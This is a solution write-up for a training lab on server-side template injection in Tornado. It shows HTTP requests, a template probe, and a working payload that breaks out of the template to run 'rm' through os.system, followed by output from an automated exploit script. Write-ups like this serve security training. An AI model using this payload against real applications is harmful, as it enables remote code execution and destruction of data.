# Lab: Basic server-side template injection (code context)

### Instructions

This lab is vulnerable to server-side template injection due to the way it unsafely uses a Tornado template. To solve the lab, review the Tornado documentation to discover how to execute arbitrary code, then delete the `morale.txt` file from Carlos's home directory.

You can log in to your own account using the following credentials: `wiener:peter` 

Hint:

Take a closer look at the "preferred name" functionality.


### Solution

Logging in with the provided credentials a "Preferred name" name drop down is found and we can select whether we want posts to display first name or nickname.

```
POST /my-account/change-blog-post-author-display HTTP/2
Host: 0af300c304b81d3680465df100f70081.web-security-academy.net
Cookie: session=RftDoh6UTwz3SXBzG9Ipvu5PSiLHgaEV
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded
Content-Length: 76
Origin: https://0af300c304b81d3680465df100f70081.web-security-academy.net
Referer: https://0af300c304b81d3680465df100f70081.web-security-academy.net/my-account
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers

blog-post-author-display=user.nickname&csrf=54wm88f8awvAnY7m5cxuxriClsn2vneM
```

Toggling this button back and forth and then making a comment on a post, we see our username alternate from `peter` to:

```
H0td0g | 03 December 2026

hi
```

Because there is likely a template engine behind this we can test the payload:

```
blog-post-author-display={{+7*7+}}&csrf=54wm88f8awvAnY7m5cxuxriClsn2vneM
```

And then going back to our original comment we find:

```
{{49}} | 03 December 2026

hi
```

Trying to leverage this into RCE with:

```
blog-post-author-display={%+import+os+%}{{os.system('rm+/home/carlos/morale.txt')}}&csrf=54wm88f8awvAnY7m5cxuxriClsn2vneM
```

We get a formatting error:

```
...line 5 _tt_tmp = % import os %}{{os.system('rm /home/carlos/morale.txt') # <string>:1 ^ SyntaxError: invalid syntax
```

We can update the payload to:

```
blog-post-author-display=user.nickname}}{%+import+os+%}{{os.system('rm+/home/carlos/morale.txt')}}&csrf=54wm88f8awvAnY7m5cxuxriClsn2vneM
```

And when the page is refreshed we see they payload deleted the file which marks the lab as solved.

### Python Solution

See `ssti_02.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Server-Side_Template_Injection/SSTI_02_basic_server-side_template_injection_code_context]
└─$ python ssti_02.py https://0a9300e504d1e8258014173e000f0018.web-security-academy.net/
[+] Using post: /post?postId=6
[+] Comment posted as wiener on: https://0a9300e504d1e8258014173e000f0018.web-security-academy.net/post?postId=6
[*] Performing SSTI to delete /home/carlos/morale.txt
[+] Payload is: user.nickname}}{% import os %}{{os.system('rm /home/carlos/morale.txt')}}
[+] Preference-change response status: 200
[*] Triggering template render at: https://0a9300e504d1e8258014173e000f0018.web-security-academy.net/post?postId=6
[+] Lab solved!
```